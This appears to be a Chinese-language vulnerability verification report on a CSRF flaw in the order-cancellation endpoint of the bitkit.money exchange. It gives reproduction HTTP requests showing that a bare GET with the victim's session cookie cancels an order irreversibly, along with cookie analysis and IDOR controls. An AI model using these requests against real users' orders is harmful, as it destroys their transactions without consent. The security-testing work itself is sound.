# bitkit.money：订单取消接口 canceledbids 零 CSRF 防护（纯 GET 写状态 + 会话 Cookie 无 SameSite）

（vuln_class = csrf；实际判据是「GET 写 + 无来源校验 + cookie 无 SameSite」三者同时成立）

## 1. 结论

`/premium_site_action-canceledbids.html?meth=post&yid=<YID>&ynd=0&lang=ru&hash=<HASH>`
是**纯 GET** 的状态写接口：
- 订单页里就是一个 `<a href>` 链接，`meth=post` 只是 query 参数，没有表单、没有 token 字段；
- 服务端**不校验** `Referer` / `Origin` / `X-Requested-With`，也没有 CSRF token/nonce；
- 属主会话一条裸 GET 即把 `bstatus_new` 订单打成 `bstatus_cancel` **终态**（取消后 payedbids / confirm_bid 均无法恢复）；
- 三条会话 cookie 全无 `SameSite`（默认 Lax），顶层 GET 导航会携带 ⇒ 可跨站取消受害者订单。

## 2. 前置条件（缺一不可）

1. 受害者（属主）在站点有 `bstatus_new` 状态订单，且验证者掌握该订单的 `yid` 与 `hash`
   —— 二者都明文出现在 `/hst_<hash>/` 页面 URL 与 HTML 的取消链接里。
2. 受害者的 `premium_session_id` / `PHPSESSID` 在浏览器中有效（cookie 无 SameSite，顶层 GET 会带）。
3. 客户端直连（平台 mitm 代理对该目标恒 502），请求间隔 ≥1.2s。
4. 只操自己自建的订单做验证；不要打真实用户订单。

## 3. 复现四步（每步都要留证）

### 3.1 确认取消入口是 GET，不是表单

```http
GET /hst_<HASH>/ HTTP/2
Host: <target>
Cookie: PHPSESSID=<...>; premium_session_id=<...>
```

```html
<a href="https://<target>/premium_site_action-canceledbids.html?meth=post&yid=<YID>&ynd=0&lang=ru&hash=<HASH>"
   class="cancel_paybutton">Отменить заявку</a>
```

→ 纯 `<a>` 直接发起 GET，无 JS 提交、无 token 字段。`meth=post` 是障眼法。

### 3.2 记录取消前基线

```http
POST /premium_site_action-refresh_status_bids.html?meth=post&yid=<YID>&ynd=0&lang=ru&auto_check=1 HTTP/2
Host: <target>
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<...>; premium_session_id=<...>

hashed=<HASH>&auto_check=1
```

→ 200 / 5372B / `bstatus=['bstatus_new']`（页面含「Отменить заявку」与倒计时）。

### 3.3 主判据：裸 GET（显式去掉三个来源头）仍写库成功

```http
GET /premium_site_action-canceledbids.html?meth=post&yid=<YID>&ynd=0&lang=ru&hash=<HASH> HTTP/2
Host: <target>
Cookie: PHPSESSID=<...>; premium_session_id=<...>
（不带 Referer / Origin / X-Requested-With）
```

→ `302`，`Location: https://<target>/hst_<HASH>/`，body 0B。

回读：

```http
POST /premium_site_action-refresh_status_bids.html?meth=post&yid=<YID>&ynd=0&lang=ru&auto_check=1
hashed=<HASH>&auto_check=1
```

→ 200 / 1881B / `bstatus=['bstatus_cancel']`，HTML 含「Отказ от оплаты」+「Заявка была отменена пользователем.」
  订单页 `/hst_<HASH>/` 66259B 亦为 `bstatus_cancel`。

**这就是无 CSRF 防护的决定性证据**：没有 Referer、没有 Origin、没有 XHR 头、没有任何 token，仍然写库成功。

### 3.4 不可恢复性（业务破坏程度）

```
GET  /premium_site_action-payedbids.html?meth=post&yid=<YID>&ynd=0&lang=ru&hash=<HASH>
  → 302，但 refresh 仍 bstatus_cancel（1881B）
POST /premium_site_action-confirm_bid.html?meth=post&yid=<YID>&ynd=0&lang=ru
  hash=<HASH>&check_rule=1
  → 200 {"status":"error","status_code":1,"status_text":"Ошибка! Системная ошибка"}，状态仍 bstatus_cancel
```

⇒ cancel 是终态，被取消后建单/确认整条链要重来。

## 4. CSRF 可达性（浏览器侧）

```
GET /exchange-<pair>/ 的 Set-Cookie：
  PHPSESSID=...; path=/
  premium_session_id=...; expires=...; path=/; secure; HttpOnly
  site_locale=...; ...; path=/; secure; HttpOnly
三条均无 SameSite 属性（默认 Lax）
```

Lax 下**顶层 GET 导航**（`<a href>` / `location.href` / 302）会携带 cookie ⇒ 攻击者只需把受害者引到构造好的
canceledbids URL（需知 yid+hash，二者都在订单页 URL 与 HTML 中），即可跨站取消其订单。

## 5. 必做的反向对照（避免误报为 IDOR）

授权绑定的是 `premium_session_id` 会话，**不是 hash**：

```
① 匿名会话（自建 PHPSESSID + premium_session_id）对他人 new 单发 GET 与 POST canceledbids
   → 均 302，属主侧 refresh 仍 200/5368B bstatus=['bstatus_new']（状态未变）
② 匿名 cookie + 属主 yid
   → 200 / 103B {"status":"error","status_code":1,"status_text":"Системная ошибка (код: anticsfr)"}
③ 非属主 premium_session_id 读该单
   → html 内嵌「Ошибка! Вы не можете управлять заявкой с другого браузера」（block_change_browser_ins）
```

⇒ 不是 hash-only IDOR；本漏洞成立前提是**受害者已登录 + 验证者掌握 yid/hash**。

另一条状态门禁：`bstatus_payed` 单发同 GET → 302 但状态仍 `bstatus_payed`（页面仍「Ваша заявка проверяется оператором」）
⇒ canceledbids 只对 new 态生效，**不构成「取消他人已付款订单」**。

## 6. 证伪条件

若属主裸 GET（去掉 Referer/Origin/XHR）后状态仍为 `bstatus_new`，则「无 CSRF 防护的 GET 写」不成立。
本次实测已变为 `bstatus_cancel`，证伪条件未触发。

## 7. 常见坑

1. **用错会话**：拿匿名 cookie 去打，只会得到 `anticsfr` 或静默无效 —— 先确认属性主会话。
2. **只测 POST 就下结论**：本接口 GET 才是真实入口；POST 同样可用但不能替代对 GET 的验证（GET 才是 CSRF 载体）。
3. **把 `meth=post` 当 POST**：它是 query 参数，不是方法。
4. **跳过不可恢复性验证**：不验证「取消后无法 restore」就无法论证业务破坏程度。
5. **把结果误报成 IDOR**：一定要做第 5 节的三条反向对照。
6. **走代理**：平台 mitm 代理对该目标恒 502，必须 trust_env=False / --noproxy '*'。